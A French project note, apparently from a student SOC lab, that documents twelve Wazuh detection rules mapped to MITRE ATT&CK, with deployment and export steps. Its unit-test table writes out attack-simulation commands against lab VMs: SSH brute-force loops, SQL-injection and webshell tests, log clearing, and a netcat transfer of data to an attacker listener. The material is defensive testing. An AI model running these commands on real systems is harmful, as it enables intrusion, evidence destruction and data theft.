---
titre: PA3 — Règles de détection et de corrélation (A3)
tags: [siem, playbook, PA3, regles, mitre]
---

# PA3 — Règles de détection (partie A3, jalon J3)

> [!warning] Document hérité — audit du 2026-12-25
> Ce document décrit le scénario historique (réseau `10.10.10.0/24`, VM `srv-web`/`srv-ad`/`pc-user`, Server Windows) et non le lab réel. Source unique : `01-Architecture/Valeurs-de-reference.md` (VMnet10 `10.10.0.0/24`, 5 clones `-ceh-blue`, Server AlmaLinux, Kali hors réseau à corriger). Voir `AUDIT-REMEDIATION-2026-12-25.md`. Ne pas présenter ce document comme une preuve d'exécution.


**Responsable :** Louki · **Relecteur :** Soufiane (qui exécute aussi les tests sur ses VM)
**Prérequis :** [[PA2-Collecte-logs]] validé (toutes les sources remontent).

Le sujet exige **au moins 8 règles** couvrant 8 thèmes, **chacune associée à une technique MITRE ATT&CK**. Le fichier livré contient **12 détections** (21 règles d'alerte + 3 briques), toutes balisées `<mitre>`.

Fichier complet : `04-Livrables/modeles/secucorp_rules.xml` dans ce coffre → à copier dans `/var/ossec/etc/rules/secucorp_rules.xml` sur `siem`.

---

## PA3-1 — Correspondance exigences ↔ règles

| Thème exigé par le sujet | Détection | Règles | MITRE ATT&CK | Niveau |
|---|---|---|---|---|
| Brute force SSH | D1 | 100101 (sur la brique 100122) | T1110.001 Password Guessing | 10 |
| Brute force RDP / authentification AD | D2 | 100102 (sur la brique 100120 : 4625, 4771, 4776) | T1110.001, T1110.003 Password Spraying | 10 |
| Connexion réussie après échecs | D3 | 100103 (SSH), 100130 (Windows) | T1110, T1078 Valid Accounts | 13 |
| Création de compte | D4 | 100104 (4720), 100131 (`useradd`) | T1136.002 / T1136.001 Create Account | 8 |
| Ajout à un groupe privilégié | D5 | 100105 (4728, 4732, 4756) | T1098 Account Manipulation | 12 |
| Commandes suspectes : PowerShell encodé | D6 | 100106 (Sysmon 1), 100132 (4104) | T1059.001 PowerShell, T1027 Obfuscated Files | 12 |
| Commandes suspectes : `whoami`, `net user`… | D7 | 100107 (unitaire), 100108 (rafale ≥ 4 en 60 s) | T1033, T1087.002, T1069.002 / T1087 | 6 / 10 |
| Création de service ou de tâche planifiée | D8 | 100109 (7045, 4697), 100133 (4698), 100136 (`schtasks /create`), 100134 (cron, clés SSH) | T1543.003, T1053.005, T1053.003, T1098.004 | 10-11 |
| Requêtes web suspectes : injection SQL | D9 | 100110 | T1190 Exploit Public-Facing Application | 8 |
| Upload de fichier, webshell | D10 | 100111 (FIM : `.php` dans `/var/www/html`), 100135 (`www-data` lance un programme) | T1505.003 Web Shell | 13 |
| Effacement des journaux | D11 | 100112 (1102, 104), 100137 (`wevtutil cl`…) | T1070.001 Clear Windows Event Logs | 14 |
| Volume de trafic sortant anormal | D12 | 100113 (Zeek : ≥ 10 Mo du LAN vers EXT en une connexion) | T1048 Exfiltration Over Alternative Protocol, T1041 | 12 |

> [!note] Pourquoi deux règles pour certains thèmes
> Une seule source peut manquer un cas. Exemple D10 : la FIM voit le **dépôt** du webshell, auditd voit son **utilisation** (Apache qui lance `id` ou `bash`). Exemple D9 : les injections envoyées en **POST** n'apparaissent pas dans `access.log` (le corps n'y est pas journalisé), c'est 100135 qui prend le relais quand l'injection aboutit à une commande.

---

## PA3-2 — Logique des règles

```mermaid
flowchart LR
  F1["5760… échecs SSH<br/>(groupe authentication_failed)"] --> B1["100122 brique SSH"]
  B1 -- "8 en 120 s, même IP" --> R1["100101 brute force SSH"]
  R1 -- "puis succès, même IP, 600 s" --> R3["100103 succès après échecs"]
  W1["4625 / 4771 / 4776"] --> B2["100120 brique Windows"]
  B2 -- "8 en 120 s, même ipAddress" --> R2["100102 brute force AD"]
  R2 -- "puis 4624, même ipAddress" --> R30["100130"]
  S1["Sysmon 1 : whoami, net…"] --> R7["100107"] -- "4 en 60 s, même machine" --> R8["100108 rafale"]
```

Trois mécanismes Wazuh sont utilisés :

| Mécanisme | Balise | Exemple |
|---|---|---|
| Enfant d'une règle existante | `<if_sid>` / `<if_group>` + `<field>` | 100105 : un événement Windows dont l'ID est 4728 et le groupe est privilégié |
| Fréquence | `frequency`, `timeframe`, `<if_matched_sid>`, `<same_srcip />` / `<same_field>` / `<same_location />` | 100101 : 8 échecs SSH de la même IP en 120 s |
| Séquence (corrélation) | `<if_group>` (événement courant) + `<if_matched_sid>` (événement passé) + `timeframe` | 100103 : un succès précédé, dans les 600 s, d'un brute force de la même IP |

---

## PA3-3 — Déploiement

```bash
# [siem] en tant que louki
sudo cp secucorp_rules.xml /var/ossec/etc/rules/secucorp_rules.xml
sudo chown wazuh:wazuh /var/ossec/etc/rules/secucorp_rules.xml && sudo chmod 660 /var/ossec/etc/rules/secucorp_rules.xml
sudo /var/ossec/bin/wazuh-analysisd -t && sudo systemctl restart wazuh-manager
```

`wazuh-analysisd -t` vérifie la syntaxe **avant** le redémarrage. S'il signale une erreur (balise inconnue, ID de parent inexistant), corriger avant de redémarrer : un manager qui ne redémarre pas ne collecte plus rien.

---

## PA3-4 — Raccorder les règles marquées ⚠

Trois règles s'accrochent à des groupes ou ID du jeu de règles Wazuh dont le nom peut varier selon la version : 100131 (`if_sid 5902`), 100134 (`audit_watch_write`), 100135 (`audit_command`). Méthode :

1. Produire l'événement réel (test de PA3-5).
2. Copier son `full_log` depuis *Discover* (`wazuh-archives-*`).
3. Le coller dans **Server management → Ruleset test** de l'interface (⚠ À VÉRIFIER, menu selon la version) ou dans `sudo /var/ossec/bin/wazuh-logtest`.
4. Lire en *Phase 3* l'**ID et les groupes** de la règle qui correspondent, et remplacer `if_group` / `if_sid` dans la règle.
5. Relancer le test jusqu'à voir la règle SecuCorp en *Phase 3*.

Même méthode pour toute règle qui ne se déclenche pas.

---

## PA3-5 — Tests unitaires

**Exécution :** Soufiane (sur ses VM) · **Observation :** Louki (alertes dans Wazuh) · Ces tests sont **génériques** et ne révèlent rien du scénario de [[PS-Scenario-attaque]].

| Règle | Test | Où | Alerte attendue |
|---|---|---|---|
| 100101 | `for i in $(seq 10); do sshpass -p <VAULT:test-password> ssh -o StrictHostKeyChecking=no test@10.20.0.20 true; done` | attacker | 100101, srcip 10.20.99.66 |
| 100103 | même boucle, puis une connexion SSH réussie avec un compte de test créé pour l'occasion | attacker | 100103 |
| 100102 | `1..10 \| % { net use \\srv-ad\IPC$ /user:SECUCORP\test Faux$_ 2>$null }` | pc-user | 100102 sur srv-ad, ipAddress 10.20.0.40 |
| 100130 | même boucle puis `net use \\srv-ad\IPC$ /user:SECUCORP\test <bon mot de passe>` | pc-user | 100130 |
| 100104 | `New-ADUser test-pa3 -Enabled $false` | srv-ad | 100104 |
| 100131 | `sudo useradd test-pa3` | srv-web | 100131 |
| 100105 | `Add-ADGroupMember "Domain Admins" test-pa3` puis le retirer | srv-ad | 100105 |
| 100106 | `powershell -enc VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAHQAZQBzAHQAIgA=` (affiche « test ») | pc-user | 100106 |
| 100132 | `IEX ("Write-Output test")` dans PowerShell | pc-user | 100132 |
| 100107 / 100108 | `whoami; whoami /groups; net user; net group "Domain Admins" /domain; nltest /dclist:secucorp` | pc-user | 100107 ×5 puis 100108 |
| 100109 | `sc.exe create TestPA3 binPath= "C:\Windows\System32\notepad.exe"` puis `sc.exe delete TestPA3` | pc-user | 100109 |
| 100133 / 100136 | `schtasks /create /tn TestPA3 /tr notepad.exe /sc once /st 23:59` puis `/delete` | pc-user | 100136 et 100133 |
| 100134 | `sudo crontab -e` (ajouter une ligne commentée) | srv-web | 100134 |
| 100110 | `curl "http://10.20.0.20/dvwa/vulnerabilities/sqli/?id=1'+or+'1'='1&Submit=Submit"` | attacker | 100110 |
| 100111 | `sudo cp /var/www/html/dvwa/index.php /var/www/html/test-pa3.php` puis le supprimer | srv-web | 100111 |
| 100135 | `sudo -u www-data id` | srv-web | 100135 |
| 100112 | journal **Application** d'une VM de test : `wevtutil cl Application` ne déclenche que 104 ; pour 1102, effacer **Security** sur `pc-user` **avant J3** uniquement, et le noter dans le [[Journal-de-bord]] | pc-user | 100112 et 100137 |
| 100113 | sur attacker : `nc -lvnp 9001 > /dev/null` ; sur srv-web : `head -c 15M /dev/urandom \| nc 10.20.99.66 9001` | srv-web → attacker | 100113 (à la **fin** de la connexion) |

Nettoyer après chaque test (comptes, service, tâche, fichiers) et noter l'heure UTC de début et de fin de la campagne de tests dans le [[Journal-de-bord]] : en partie B, ces alertes de test devront être **écartées comme faux positifs connus**.

> [!example] 📸 CAPTURE `PA3-5-01` à `PA3-5-12` — Une capture par détection
> **Quoi :** l'alerte dans **Threat Hunting / Events** dépliée : `rule.id`, `rule.description`, `rule.mitre.id`, l'agent et l'heure.
> **Fichier :** `captures/PA3/PA3-5-<nn>_siem_AAAAMMJJ_louki.png`
> **Rapport :** annexe L2/L3 (preuve que chaque règle fonctionne).

> [!example] 📸 CAPTURE `PA3-5-13` — Vue MITRE ATT&CK
> **Quoi :** module **MITRE ATT&CK** de Wazuh après les tests : les tactiques couvertes s'allument.
> **Fichier :** `captures/PA3/PA3-5-13_siem_AAAAMMJJ_louki.png`
> **Rapport :** §3 Architecture du SIEM (couverture de détection).

Résultats consignés dans `siem/tests-regles.md` :

```markdown
| Règle | Test exécuté (UTC) | Par | Alerte reçue (UTC) | Résultat | Capture |
|---|---|---|---|---|---|
| 100101 | 2026-12-10T09:12:00Z | soufiane | 2026-12-10T09:12:07Z | ✅ | PA3-5-01 |
```

---

## PA3-6 — Export (livrable L3) et gel du SIEM

```bash
# [siem]
sudo cp /var/ossec/etc/rules/secucorp_rules.xml ~/export/
sudo tar czf ~/export/wazuh-shared-agent-conf.tgz -C /var/ossec/etc/shared windows dc linux-web network
sha256sum ~/export/* > ~/export/SHA256SUMS
```

Prendre l'instantané VMware **`siem-J3-regles-validees`**.

> [!tip] 💾 COMMIT
> **Branche :** `louki/pa3-regles` · **Fichiers :** `siem/wazuh/rules/secucorp_rules.xml`, `siem/tests-regles.md`, `livrables/L3/` (XML + SHA256SUMS)
> **Message :** `feat(regles): 12 détections MITRE testées (100101-100137)`

**Jalon J3 atteint quand :** les 12 détections ont produit leur alerte de test, le tableau de bord ([[PA4-Tableau-de-bord-SOC]]) est exporté, la fenêtre d'installation est fermée, et Soufiane a le **feu vert** pour l'attaque.
